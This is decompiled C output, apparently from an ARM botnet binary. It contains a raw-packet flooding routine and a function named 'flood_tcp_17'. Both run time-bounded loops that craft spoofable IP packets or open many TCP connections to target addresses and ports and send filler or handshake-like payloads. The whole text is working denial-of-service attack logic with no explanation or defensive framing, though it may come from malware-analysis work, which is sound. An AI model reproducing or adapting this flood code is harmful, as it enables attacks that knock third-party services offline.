            bVar26 = (uint)uVar28 < uVar12;
            if ((int)(iVar6 - (iVar13 + (uint)bVar26)) < 0 ==
                (SBORROW4(iVar6,iVar13) != SBORROW4(iVar6 - iVar13,(uint)bVar26))) break;
            uVar20 = local_6b4;
            if ((int)local_6b4 < (int)local_6a0) {
              uVar5 = FUN_0004a714();
              FUN_00043da0(uVar5,(1 - local_6b4) + local_69c);
              uVar20 = extraout_r1 + local_6b4;
            }
            uVar17 = DAT_00012a40;
            uVar22 = param_1[0x40b];
            if ((int)uVar22 < 1) {
              if ((int)DAT_00012a28 <= (int)uVar20) {
                uVar20 = DAT_00012a28;
              }
              if (*(int *)(DAT_00012a34 + 0x11e90) == 0) {
                puVar15 = (undefined1 *)(iVar4 + 0x11e1b);
                do {
                  uVar1 = FUN_0004a714();
                  puVar15 = puVar15 + 1;
                  *puVar15 = uVar1;
                } while (puVar19 != puVar15);
                *(undefined4 *)(DAT_00012a38 + 0x11ecc) = 1;
              }
              memcpy(auStack_654,DAT_00012a3c + 0x11edc,uVar20);
            }
            else {
              if ((int)DAT_00012a40 <= (int)uVar22) {
                uVar22 = DAT_00012a40;
              }
              memcpy(auStack_654,(int)param_1 + 0x29,uVar22);
              uVar20 = uVar22;
              if ((param_1[7] != 0) &&
                 (uVar14 = (uint)*(ushort *)((int)param_1 + 0x16), (int)uVar22 < (int)uVar14)) {
                uVar20 = uVar14;
                if ((int)uVar17 <= (int)uVar14) {
                  uVar20 = uVar17;
                }
                if (param_1[0x42d] == 0) {
                  if ((int)uVar22 < (int)uVar20) {
                    puVar15 = local_670 + uVar22 + 0x1b;
                    iVar6 = 0;
                    do {
                      FUN_00043da0(iVar6,uVar22);
                      iVar6 = iVar6 + 1;
                      puVar15 = puVar15 + 1;
                      *puVar15 = *(undefined1 *)((int)param_1 + 0x29 + extraout_r1_03);
                    } while (uVar20 - uVar22 != iVar6);
                  }
                }
                else if ((int)uVar22 < (int)uVar20) {
                  puVar15 = local_670 + uVar22 + 0x1b;
                  do {
                    uVar1 = FUN_0004a714();
                    puVar15 = puVar15 + 1;
                    *puVar15 = uVar1;
                  } while (puVar15 != auStack_654 + (uVar20 - 1));
                }
              }
            }
            uVar2 = FUN_0004a714();
            iVar16 = 0;
            local_66c = htons(uVar2);
            iVar6 = FUN_0004a714();
            bVar10 = (byte)iVar6 & 0x3f;
            if (iVar6 < 1) {
              bVar10 = -(-(byte)iVar6 & 0x3f);
            }
            local_668 = bVar10 + 0x40;
            local_66e = htons(uVar20 + 0x1c & 0xffff);
            do {
              if (iVar7 < 2) {
                local_67c = param_1[1];
              }
              else {
                local_67c = param_1[iVar16 + 0x42e];
              }
              local_680 = *param_1;
              uStack_678 = param_1[2];
              uStack_674 = param_1[3];
              local_660 = local_67c;
              local_664 = FUN_00031de0(param_1 + 0x442);
              local_656 = htons(sVar25);
              local_65a = 0;
              local_65a = FUN_0001b74c(local_65c,uVar20 + 8);
              local_666 = 0;
              local_666 = FUN_0001b74c(local_670,0x14);
              iVar6 = sendto(iVar3,local_670,uVar20 + 0x1c,0,&local_680,0x10);
              if (0 < iVar6) {
                sVar25 = sVar25 + 1;
              }
              if (0 < (int)uVar21) {
                uVar17 = uVar9;
                if ((int)uVar9 < (int)uVar11) {
                  uVar5 = FUN_0004a714(iVar6);
                  FUN_00043da0(uVar5,(uVar11 + 1) - uVar9);
                  uVar17 = extraout_r1_00 + uVar9;
                }
                FUN_0004f504(uVar17);
              }
              iVar16 = iVar16 + 1;
            } while (iVar8 != iVar16);
          } while (*(char *)(param_1 + 5) != '\0');
        }
      }
      else {
        local_6b8 = FUN_000499e8(param_1[9]);
        iVar4 = DAT_00012a44;
        local_694 = local_6b8;
        if (*(char *)(param_1 + 10) != ' ') {
          uVar20 = -1 << (uint)(byte)(0x20 - *(char *)(param_1 + 10));
          local_694 = local_6b8 & uVar20;
          local_6b8 = ~uVar20 | local_6b8;
        }
        local_680 = *param_1;
        local_67c = param_1[1];
        uStack_678 = param_1[2];
        uStack_674 = param_1[3];
        if (*(char *)(param_1 + 5) != '\0') {
          puVar19 = (undefined1 *)(DAT_00012a44 + 0x12783);
          sVar25 = 0;
          do {
            while( true ) {
              uVar28 = time(0);
              iVar6 = (int)((ulonglong)uVar28 >> 0x20);
              bVar26 = (uint)uVar28 < uVar12;
              if ((int)(iVar6 - (iVar13 + (uint)bVar26)) < 0 ==
                  (SBORROW4(iVar6,iVar13) != SBORROW4(iVar6 - iVar13,(uint)bVar26)))
              goto LAB_00012054;
              uVar20 = local_6b4;
              if ((int)local_6b4 < (int)local_6a0) {
                uVar5 = FUN_0004a714();
                FUN_00043da0(uVar5,(1 - local_6b4) + local_69c);
                uVar20 = extraout_r1_01 + local_6b4;
              }
              uVar17 = DAT_00012a40;
              uVar22 = param_1[0x40b];
              if ((int)uVar22 < 1) {
                local_6b0 = DAT_00012a28;
                if ((int)uVar20 < (int)DAT_00012a28) {
                  local_6b0 = uVar20;
                }
                if (*(int *)(DAT_00012a48 + 0x1222c) == 0) {
                  puVar15 = (undefined1 *)(iVar4 + 0x121a7);
                  do {
                    uVar1 = FUN_0004a714();
                    puVar15 = puVar15 + 1;
                    *puVar15 = uVar1;
                  } while (puVar19 != puVar15);
                  *(undefined4 *)(DAT_00012a4c + 0x1226c) = 1;
                }
                memcpy(auStack_654,DAT_00012a50 + 0x1227c,local_6b0);
              }
              else {
                if ((int)DAT_00012a40 <= (int)uVar22) {
                  uVar22 = DAT_00012a40;
                }
                memcpy(auStack_654,(int)param_1 + 0x29,uVar22);
                local_6b0 = uVar22;
                if ((param_1[7] != 0) &&
                   (uVar20 = (uint)*(ushort *)((int)param_1 + 0x16), (int)uVar22 < (int)uVar20)) {
                  local_6b0 = uVar17;
                  if ((int)uVar20 < (int)uVar17) {
                    local_6b0 = uVar20;
                  }
                  if (param_1[0x42d] == 0) {
                    if ((int)uVar22 < (int)local_6b0) {
                      puVar15 = local_670 + uVar22 + 0x1b;
                      iVar6 = 0;
                      do {
                        FUN_00043da0(iVar6,uVar22);
                        iVar6 = iVar6 + 1;
                        puVar15 = puVar15 + 1;
                        *puVar15 = *(undefined1 *)((int)param_1 + 0x29 + extraout_r1_02);
                      } while (local_6b0 - uVar22 != iVar6);
                    }
                  }
                  else if ((int)uVar22 < (int)local_6b0) {
                    puVar15 = local_670 + uVar22 + 0x1b;
                    do {
                      uVar1 = FUN_0004a714();
                      puVar15 = puVar15 + 1;
                      *puVar15 = uVar1;
                    } while (auStack_654 + (local_6b0 - 1) != puVar15);
                  }
                }
              }
              uVar20 = local_6b0 + 0x1c;
              local_66e = htons(uVar20 & 0xffff);
              if (*(char *)(param_1 + 10) == ' ') break;
              if (*(char *)(param_1 + 10) == '\x1f') {
                iVar16 = local_6b0 + 8;
                local_67c = FUN_00048330(local_694);
                puVar23 = param_1 + 0x442;
                local_660 = local_67c;
                local_664 = FUN_00031de0(puVar23);
                uVar2 = FUN_0004a714();
                local_66c = htons(uVar2);
                iVar6 = FUN_0004a714();
                bVar10 = (byte)iVar6 & 0x3f;
                if (iVar6 < 1) {
                  bVar10 = -(-(byte)iVar6 & 0x3f);
                }
                local_668 = bVar10 + 0x40;
                local_656 = htons(sVar25);
                local_65a = 0;
                local_65a = FUN_0001b74c(local_65c,iVar16);
                local_666 = 0;
                local_666 = FUN_0001b74c(local_670,0x14);
                iVar6 = sendto(iVar3,local_670,uVar20,0,&local_680,0x10);
                if (0 < iVar6) {
                  sVar25 = sVar25 + 1;
                }
                local_67c = FUN_00048330(local_6b8);
                local_660 = local_67c;
                local_664 = FUN_00031de0(puVar23);
                uVar2 = FUN_0004a714();
                local_66c = htons(uVar2);
                iVar6 = FUN_0004a714();
                bVar10 = (byte)iVar6 & 0x3f;
                if (iVar6 < 1) {
                  bVar10 = -(-(byte)iVar6 & 0x3f);
                }
                local_668 = bVar10 + 0x40;
                local_656 = htons(sVar25);
                local_65a = 0;
                local_65a = FUN_0001b74c(local_65c,iVar16);
                local_666 = 0;
                local_666 = FUN_0001b74c(local_670,0x14);
                iVar6 = sendto(iVar3,local_670,uVar20,0,&local_680,0x10);
                if (0 < iVar6) {
                  sVar25 = sVar25 + 1;
                }
                if (1 < iVar7) {
                  iVar18 = 1;
                  puVar24 = param_1 + 0x42e;
                  do {
                    puVar24 = puVar24 + 1;
                    local_67c = *puVar24;
                    local_660 = local_67c;
                    local_664 = FUN_00031de0(puVar23);
                    iVar18 = iVar18 + 1;
                    uVar2 = FUN_0004a714();
                    local_66c = htons(uVar2);
                    iVar6 = FUN_0004a714();
                    bVar10 = (byte)iVar6 & 0x3f;
                    if (iVar6 < 1) {
                      bVar10 = -(-(byte)iVar6 & 0x3f);
                    }
                    local_668 = bVar10 + 0x40;
                    local_656 = htons(sVar25);
                    local_65a = 0;
                    local_65a = FUN_0001b74c(local_65c,iVar16);
                    local_666 = 0;
                    local_666 = FUN_0001b74c(local_670,0x14);
                    iVar6 = sendto(iVar3,local_670,uVar20,0,&local_680,0x10);
                    if (0 < iVar6) {
                      sVar25 = sVar25 + 1;
                    }
                  } while (iVar18 < iVar8);
                }
                goto LAB_000127bc;
              }
              if (local_694 + 1 < local_6b8) {
                uVar17 = local_694 + 1;
                do {
                  local_67c = FUN_00048330(uVar17);
                  uVar17 = uVar17 + 1;
                  local_660 = local_67c;
                  local_664 = FUN_00031de0(param_1 + 0x442);
                  uVar2 = FUN_0004a714();
                  local_66c = htons(uVar2);
                  iVar6 = FUN_0004a714();
                  bVar10 = (byte)iVar6 & 0x3f;
                  if (iVar6 < 1) {
                    bVar10 = -(-(byte)iVar6 & 0x3f);
                  }
                  local_668 = bVar10 + 0x40;
                  local_656 = htons(sVar25);
                  local_65a = 0;
                  local_65a = FUN_0001b74c(local_65c,local_6b0 + 8);
                  local_666 = 0;
                  local_666 = FUN_0001b74c(local_670,0x14);
                  iVar6 = sendto(iVar3,local_670,uVar20,0,&local_680,0x10);
                  if (0 < iVar6) {
                    sVar25 = sVar25 + 1;
                  }
                } while (uVar17 < local_6b8);
              }
              if (1 < iVar7) {
                iVar6 = 1;
                puVar23 = param_1 + 0x42e;
                do {
                  puVar23 = puVar23 + 1;
                  local_67c = *puVar23;
                  local_660 = local_67c;
                  local_664 = FUN_00031de0(param_1 + 0x442);
                  iVar6 = iVar6 + 1;
                  uVar2 = FUN_0004a714();
                  local_66c = htons(uVar2);
                  iVar16 = FUN_0004a714();
                  bVar10 = (byte)iVar16 & 0x3f;
                  if (iVar16 < 1) {
                    bVar10 = -(-(byte)iVar16 & 0x3f);
                  }
                  local_668 = bVar10 + 0x40;
                  local_656 = htons(sVar25);
                  local_65a = 0;
                  local_65a = FUN_0001b74c(local_65c,local_6b0 + 8);
                  local_666 = 0;
                  local_666 = FUN_0001b74c(local_670,0x14);
                  iVar16 = sendto(iVar3,local_670,uVar20,0,&local_680,0x10);
                  if (0 < iVar16) {
                    sVar25 = sVar25 + 1;
                  }
                } while (iVar6 < iVar8);
              }
LAB_00012494:
              if (*(char *)(param_1 + 5) == '\0') goto LAB_00012054;
            }
            local_67c = FUN_00048330(local_694);
            local_660 = local_67c;
            local_664 = FUN_00031de0(param_1 + 0x442);
            uVar2 = FUN_0004a714();
            local_66c = htons(uVar2);
            iVar6 = FUN_0004a714();
            bVar10 = (byte)iVar6 & 0x3f;
            if (iVar6 < 1) {
              bVar10 = -(-(byte)iVar6 & 0x3f);
            }
            local_668 = bVar10 + 0x40;
            local_656 = htons(sVar25);
            local_65a = 0;
            local_65a = FUN_0001b74c(local_65c,local_6b0 + 8);
            local_666 = 0;
            local_666 = FUN_0001b74c(local_670,0x14);
            iVar6 = sendto(iVar3,local_670,uVar20,0,&local_680,0x10);
            if (0 < iVar6) {
              sVar25 = sVar25 + 1;
            }
            if (1 < iVar7) {
              iVar16 = 1;
              puVar23 = param_1 + 0x42e;
              do {
                puVar23 = puVar23 + 1;
                local_67c = *puVar23;
                local_660 = local_67c;
                local_664 = FUN_00031de0(param_1 + 0x442);
                iVar16 = iVar16 + 1;
                uVar2 = FUN_0004a714();
                local_66c = htons(uVar2);
                iVar6 = FUN_0004a714();
                bVar10 = (byte)iVar6 & 0x3f;
                if (iVar6 < 1) {
                  bVar10 = -(-(byte)iVar6 & 0x3f);
                }
                local_668 = bVar10 + 0x40;
                local_656 = htons(sVar25);
                local_65a = 0;
                local_65a = FUN_0001b74c(local_65c,local_6b0 + 8);
                local_666 = 0;
                local_666 = FUN_0001b74c(local_670,0x14);
                iVar6 = sendto(iVar3,local_670,uVar20,0,&local_680,0x10);
                if (0 < iVar6) {
                  sVar25 = sVar25 + 1;
                }
              } while (iVar16 < iVar8);
            }
LAB_000127bc:
            if ((int)uVar21 < 1) goto LAB_00012494;
            uVar20 = uVar9;
            if ((int)uVar9 < (int)uVar11) {
              uVar5 = FUN_0004a714(iVar6);
              FUN_00043da0(uVar5,(uVar11 + 1) - uVar9);
              uVar20 = extraout_r1_04 + uVar9;
            }
            FUN_0004f504(uVar20);
          } while (*(char *)(param_1 + 5) != '\0');
        }
      }
    }
LAB_00012054:
    close(iVar3);
  }
  return 0;
}

/* ==== flood_tcp_17  @0x0001ab94 ==== */
undefined4 flood_tcp_17(int param_1)

{
  byte bVar1;
  int *piVar2;
  int iVar3;
  int *piVar4;
  uint uVar5;
  uint uVar6;
  uint uVar7;
  int iVar8;
  uint uVar9;
  byte *pbVar10;
  undefined4 uVar11;
  int *piVar12;
  undefined4 *puVar13;
  byte bVar14;
  undefined1 *puVar15;
  uint uVar16;
  int extraout_r1;
  int extraout_r1_00;
  int extraout_r1_01;
  uint uVar17;
  uint uVar18;
  uint uVar19;
  int *piVar20;
  int iVar21;
  undefined1 *puVar22;
  byte *pbVar23;
  uint *puVar24;
  uint uVar25;
  int iVar26;
  int iVar27;
  int iVar28;
  uint uVar29;
  uint uVar30;
  int *piVar31;
  int iVar32;
  int *piVar33;
  int iVar34;
  int *piVar35;
  int iVar36;
  byte *pbVar37;
  byte *pbVar38;
  bool bVar39;
  bool bVar40;
  undefined4 uVar41;
  longlong lVar42;
  undefined8 uVar43;
  uint local_32e4;
  int local_32bc;
  int local_329c;
  undefined1 local_326c [4];
  int local_3268 [2];
  undefined2 local_3260;
  undefined2 local_325e;
  undefined4 local_325c [3];
  undefined1 auStack_3250 [15];
  byte bStack_3241;
  undefined4 local_3240;
  undefined4 local_323c;
  undefined4 local_3238;
  undefined4 local_3234;
  int local_3040 [1024];
  int local_2040;
  undefined4 local_203c;
  byte abStack_204 [17];
  byte abStack_1f3 [439];
  
  if (param_1 != 0) {
    if (*(int *)(DAT_0001b70c + 0x1abbc) == 0) {
      FUN_00017aac();
    }
    uVar25 = *(uint *)(param_1 + 0x13d4);
    uVar17 = *(uint *)(param_1 + 0x13d8);
    iVar34 = *(int *)(param_1 + 0x13b4);
    if (3 < uVar25) {
      uVar25 = 1;
    }
    if ((int)uVar17 < 1) {
      uVar17 = 0x2fc;
    }
    if (iVar34 < 1) {
      iVar34 = 0x100;
    }
    else if (0x3ff < iVar34) {
      iVar34 = 0x400;
    }
    piVar2 = (int *)FUN_000459d4(iVar34,4);
    iVar3 = FUN_000459d4(iVar34,4);
    piVar4 = (int *)FUN_000459d4(iVar34,4);
    if (piVar4 == (int *)0x0 || (iVar3 == 0 || piVar2 == (int *)0x0)) {
      thunk_FUN_000463a8(piVar2);
      thunk_FUN_000463a8(iVar3);
      thunk_FUN_000463a8(piVar4);
    }
    else {
      memset(piVar2,0xff,iVar34 * 4);
      if (uVar25 == 2) {
        puVar13 = (undefined4 *)thunk_FUN_000472c4(0x480);
        if (puVar13 == (undefined4 *)0x0) {
          uVar41 = 0;
        }
        else {
          *puVar13 = DAT_0001b740;
          *(undefined1 *)(puVar13 + 1) = 8;
          memset((int)puVar13 + 5,0x41,0x400);
          *(undefined1 *)((int)puVar13 + 0x405) = 0x99;
          *(short *)((int)puVar13 + 0x406) = (short)DAT_0001b744;
          uVar41 = DAT_0001b748;
        }
      }
      else {
        puVar13 = (undefined4 *)0x0;
        uVar41 = 0;
      }
      uVar5 = time(0);
      uVar6 = FUN_0004f2a4();
      *(uint *)(DAT_0001b710 + 0x1acb4) = uVar6 ^ uVar5;
      lVar42 = time(0);
      uVar5 = *(uint *)(param_1 + 0x10);
      if (uVar5 == 0) {
        uVar5 = 0x1e;
      }
      iVar26 = (int)(lVar42 + (ulonglong)uVar5 >> 0x20);
      iVar27 = *(int *)(param_1 + 0x10f8);
      iVar28 = iVar27;
      if (iVar27 < 1) {
        iVar28 = 1;
      }
      uVar7 = FUN_00049a0c(*(undefined2 *)(param_1 + 2));
      uVar18 = *(uint *)(param_1 + 0x1100);
      uVar6 = *(uint *)(param_1 + 0x10fc);
      if ((int)*(uint *)(param_1 + 0x10fc) <= (int)uVar7) {
        uVar6 = uVar7;
      }
      uVar29 = *(uint *)(param_1 + 0x1104) & ~((int)*(uint *)(param_1 + 0x1104) >> 0x1f);
      uVar30 = uVar18 & ~((int)uVar18 >> 0x1f);
      if (*(char *)(param_1 + 0x14) != '\0') {
        bVar40 = 2 < uVar25;
        bVar39 = uVar25 == 3;
        if (!bVar39) {
          bVar40 = uVar25 != 0;
        }
        uVar19 = uVar18;
        if (!bVar40 || (bVar39 || uVar25 == 1)) {
          uVar19 = 1;
        }
        if (bVar40 && (!bVar39 && uVar25 != 1)) {
          uVar19 = 0;
        }
        if (uVar25 == 1) {
          bVar14 = 1;
        }
        else {
          bVar14 = 2;
        }
        piVar20 = (int *)(iVar3 + -4);
        piVar35 = piVar20 + iVar34;
        do {
          uVar43 = time(0);
          iVar8 = (int)((ulonglong)uVar43 >> 0x20);
          uVar16 = (uint)uVar43;
          bVar40 = uVar16 < (uint)(lVar42 + (ulonglong)uVar5);
          if ((int)(iVar8 - (iVar26 + (uint)bVar40)) < 0 ==
              (SBORROW4(iVar8,iVar26) != SBORROW4(iVar8 - iVar26,(uint)bVar40))) break;
          if (0 < (int)uVar18) {
            uVar9 = uVar30;
            if ((int)uVar30 < (int)uVar29) {
              uVar11 = FUN_0004a714(uVar16);
              FUN_00043da0(uVar11,(uVar29 + 1) - uVar30);
              uVar9 = extraout_r1_01 + uVar30;
            }
            FUN_0004f504(uVar9);
          }
          local_32bc = DAT_0001b714;
          local_329c = 0;
          do {
            local_32e4 = uVar7;
            do {
              if (iVar27 < 2) {
                local_325c[0] = *(undefined4 *)(param_1 + 4);
              }
              else {
                local_325c[0] = *(undefined4 *)(param_1 + 0x10b8 + local_329c * 4);
              }
              local_3260 = 2;
              local_325e = htons(local_32e4 & 0xffff);
              FUN_000483c0(2,local_325c,auStack_3250,0x10);
              piVar31 = piVar20;
              piVar33 = piVar2;
              piVar12 = piVar4;
              do {
                while (piVar31 = piVar31 + 1, *piVar31 != 0) {
LAB_0001aea8:
                  piVar33 = piVar33 + 1;
                  piVar12 = piVar12 + 1;
                  if (piVar35 == piVar31) goto LAB_0001af64;
                }
                iVar8 = socket(2,1,0);
                if (iVar8 < 0) goto LAB_0001aea8;
                FUN_000455fc(iVar8,4,0x800);
                local_2040 = 1;
                setsockopt(iVar8,1,2,&local_2040,4);
                setsockopt(iVar8,6,1,&local_2040,4);
                FUN_00047db4(iVar8,&local_3260,0x10);
                *piVar33 = iVar8;
                *piVar31 = 1;
                iVar8 = time(0);
                piVar33 = piVar33 + 1;
                *piVar12 = iVar8;
                piVar12 = piVar12 + 1;
              } while (piVar35 != piVar31);
LAB_0001af64:
              iVar8 = time(0);
              piVar31 = piVar20;
              piVar33 = piVar2;
              piVar12 = piVar4;
              do {
                while ((piVar31 = piVar31 + 1, *piVar31 != 1 || (iVar8 - *piVar12 < 3))) {
                  piVar12 = piVar12 + 1;
                  piVar33 = piVar33 + 1;
                  if (piVar35 == piVar31) goto LAB_0001afdc;
                }
                close(*piVar33);
                *piVar33 = -1;
                piVar12 = piVar12 + 1;
                piVar33 = piVar33 + 1;
                *piVar31 = 0;
              } while (piVar35 != piVar31);
LAB_0001afdc:
              iVar21 = 0;
              piVar31 = piVar20;
              iVar8 = 0;
              do {
                piVar31 = piVar31 + 1;
                iVar32 = iVar8;
                if (*piVar31 == 1) {
                  (&local_203c)[iVar8 * 2 + -1] = piVar2[iVar21];
                  local_3040[iVar8] = iVar21;
                  iVar32 = iVar8 + 1;
                  *(undefined2 *)(&local_203c + iVar8 * 2) = 4;
                }
                iVar21 = iVar21 + 1;
                iVar8 = iVar32;
              } while (piVar35 != piVar31);
              if (0 < iVar32) {
                piVar33 = &local_2040;
                FUN_0004a9e0(piVar33,iVar32,1);
                iVar8 = 0;
                piVar31 = local_3040;
                do {
                  if ((*(ushort *)((int)piVar33 + 6) & 4) != 0) {
                    iVar21 = *piVar31;
                    local_3240 = 4;
                    FUN_00048248(piVar2[iVar21],1,4,local_3268,&local_3240);
                    uVar11 = 2;
                    if (local_3268[0] != 0) {
                      close(piVar2[iVar21]);
                      uVar11 = 0;
                      piVar2[iVar21] = -1;
                    }
                    *(undefined4 *)(iVar3 + iVar21 * 4) = uVar11;
                  }
                  iVar8 = iVar8 + 1;
                  piVar33 = piVar33 + 2;
                  piVar31 = piVar31 + 1;
                } while (iVar32 != iVar8);
              }
              piVar31 = piVar2;
              piVar33 = piVar20;
              do {
                piVar33 = piVar33 + 1;
                if (*piVar33 == 2) {
                  iVar8 = *piVar31;
                  if (uVar19 == 0) {
LAB_0001b058:
                    if (puVar13 != (undefined4 *)0x0 && uVar25 == 2) {
                      FUN_0001747c(iVar8,puVar13,uVar41);
                    }
                  }
                  else {
                    puVar15 = auStack_3250;
                    if (*(char *)(param_1 + local_32bc) != '\0') {
                      puVar15 = (undefined1 *)(param_1 + local_32bc);
                    }
                    uVar9 = strlen(puVar15);
                    local_3240 = local_3240 & 0xffffff00;
                    uVar16 = uVar17;
                    if ((uVar17 & 0xffffff80) == 0) {
                      puVar22 = (undefined1 *)((int)&local_3240 + 1);
                      pbVar10 = (byte *)0x3;
                      iVar21 = 2;
                    }
                    else {
                      pbVar10 = (byte *)&local_3240;
                      iVar32 = 0;
                      do {
                        iVar21 = iVar32;
                        bVar1 = (byte)uVar16;
                        uVar16 = uVar16 >> 7;
                        pbVar10 = pbVar10 + 1;
                        *pbVar10 = bVar1 | 0x80;
                        iVar32 = iVar21 + 1;
                      } while ((uVar16 & 0xffffff80) != 0);
                      pbVar10 = (byte *)(iVar21 + 4);
                      puVar22 = (undefined1 *)((int)&local_3240 + iVar21 + 2);
                      iVar21 = iVar21 + 3;
                    }
                    *puVar22 = (char)uVar16;
                    pbVar37 = (byte *)((int)&local_3240 + iVar21);
                    uVar16 = uVar9;
                    if ((uVar9 & 0xffffff80) != 0) {
                      pbVar38 = &bStack_3241 + iVar21;
                      do {
                        bVar1 = (byte)uVar16;
                        uVar16 = uVar16 >> 7;
                        pbVar23 = pbVar38 + (2 - (int)pbVar37);
                        pbVar38 = pbVar38 + 1;
                        *pbVar38 = bVar1 | 0x80;
                      } while ((uVar16 & 0xffffff80) != 0);
                      pbVar37 = pbVar37 + (int)pbVar23;
                      pbVar10 = pbVar10 + (int)pbVar23;
                    }
                    *pbVar37 = (byte)uVar16;
                    memcpy((byte *)((int)&local_3240 + (int)pbVar10),puVar15,uVar9);
                    pbVar10 = pbVar10 + uVar9;
                    *(byte *)((int)&local_3240 + (int)pbVar10) = (byte)(local_32e4 >> 8);
                    *(byte *)((int)&local_3240 + (int)(pbVar10 + 1)) = (byte)local_32e4;
                    *(byte *)((int)&local_3240 + (int)(pbVar10 + 2)) = bVar14;
                    FUN_0001747c(iVar8,&local_3240,pbVar10 + 3);
                    uVar16 = DAT_0001b730;
                    if (uVar25 == 1) {
                      local_326c[0] = 0;
                      iVar21 = 0x32;
                      local_3268[0] = CONCAT31(local_3268[0]._1_3_,1);
                      while( true ) {
                        iVar32 = send(iVar8,local_3268,1,0x4000);
                        if (0 < iVar32) break;
                        if (((iVar32 == 0) || (piVar12 = (int *)FUN_00045598(), *piVar12 != 0xb)) ||
                           (iVar21 = iVar21 + -1, iVar21 == 0)) goto LAB_0001b490;
                        local_3240 = 0;
                        local_323c = 0;
                        local_3234 = 0;
                        local_3238 = DAT_0001b73c;
                        FUN_0004f1b0(&local_3240);
                      }
                      iVar21 = 0x32;
                      while( true ) {
                        iVar32 = send(iVar8,local_326c,1,0x4000);
                        if ((((0 < iVar32) || (iVar32 == 0)) ||
                            (piVar12 = (int *)FUN_00045598(), *piVar12 != 0xb)) ||
                           (iVar21 = iVar21 + -1, iVar21 == 0)) break;
                        local_3240 = 0;
                        local_323c = 0;
                        local_3234 = 0;
                        local_3238 = DAT_0001b73c;
                        FUN_0004f1b0(&local_3240);
                      }
LAB_0001b490:
                      uVar43 = time(0);
                      local_3238 = CONCAT31(local_3238._1_3_,(char)uVar43);
                      local_323c = CONCAT31(CONCAT12((char)((ulonglong)uVar43 >> 8),
                                                     CONCAT11((char)((ulonglong)uVar43 >> 0x10),
                                                              (char)((ulonglong)uVar43 >> 0x18))),
                                            (char)((ulonglong)uVar43 >> 0x20));
                      local_3240 = CONCAT13((char)((ulonglong)uVar43 >> 0x28),
                                            CONCAT12((char)((ulonglong)uVar43 >> 0x30),
                                                     CONCAT11((char)((ulonglong)uVar43 >> 0x38),1)))
                      ;
                      FUN_0001747c(iVar8,&local_3240,9);
                    }
                    else {
                      if (uVar25 == 0) {
                        iVar32 = *(int *)(DAT_0001b72c + 0x1b3f4);
                        uVar11 = strlen(iVar32);
                        uVar9 = *(int *)(DAT_0001b734 + 0x1b398) * DAT_0001b720 + 0x3039;
                        iVar36 = uVar9 + (uint)((ulonglong)uVar16 * (ulonglong)uVar9 >> 0x22) * -0xd
                                 + 3;
                        iVar21 = 0;
                        pbVar10 = (byte *)&local_3240;
                        do {
                          iVar21 = iVar21 + 1;
                          uVar9 = uVar9 * DAT_0001b720 + 0x3039;
                          FUN_00043b60(uVar9,uVar11);
                          *pbVar10 = *(byte *)(iVar32 + extraout_r1_00);
                          pbVar10 = pbVar10 + 1;
                        } while (iVar21 < iVar36);
                        *(byte *)((int)&local_3240 + iVar36) = 0;
                        puVar24 = (uint *)(DAT_0001b738 + 0x1b43c);
                      }
                      else {
                        if (uVar25 != 3) goto LAB_0001b058;
                        iVar21 = *(int *)(DAT_0001b718 + 0x1b270);
                        uVar11 = strlen(iVar21);
                        uVar9 = *(int *)(DAT_0001b71c + 0x1b214) * DAT_0001b720 + 0x3039;
                        uVar16 = (uint)((ulonglong)DAT_0001b724 * (ulonglong)uVar9 >> 0x20);
                        iVar36 = 0;
                        iVar32 = (uVar9 - ((uVar16 & 0xfffffff0) + (uVar16 >> 4))) + 0x14;
                        pbVar10 = (byte *)&local_3240;
                        do {
                          iVar36 = iVar36 + 1;
                          uVar9 = uVar9 * DAT_0001b720 + 0x3039;
                          FUN_00043b60(uVar9,uVar11);
                          *pbVar10 = *(byte *)(iVar21 + extraout_r1);
                          pbVar10 = pbVar10 + 1;
                        } while (iVar36 < iVar32);
                        puVar24 = (uint *)(DAT_0001b728 + 0x1b2a4);
                        *(byte *)((int)&local_3240 + iVar32) = 0;
                      }
                      *puVar24 = uVar9;
                      FUN_00017600(iVar8,&local_3240,uVar17);
                    }
                  }
                  close(iVar8);
                  *piVar33 = 0;
                  *piVar31 = -1;
                }
                piVar31 = piVar31 + 1;
              } while (piVar35 != piVar33);
              local_32e4 = local_32e4 + 1;
            } while ((int)local_32e4 <= (int)uVar6);
            local_329c = local_329c + 1;
            local_32bc = local_32bc + 0x100;
          } while (iVar28 != local_329c);
        } while (*(char *)(param_1 + 0x14) != '\0');
      }
      piVar20 = piVar2 + -1;
      piVar35 = piVar20 + iVar34;
      do {
        piVar20 = piVar20 + 1;
        if (*piVar20 != -1) {
          close();
        }
      } while (piVar20 != piVar35);
      thunk_FUN_000463a8(piVar2);
      thunk_FUN_000463a8(iVar3);
      thunk_FUN_000463a8(piVar4);
      thunk_FUN_000463a8(puVar13);
    }
  }
  return 0;
}
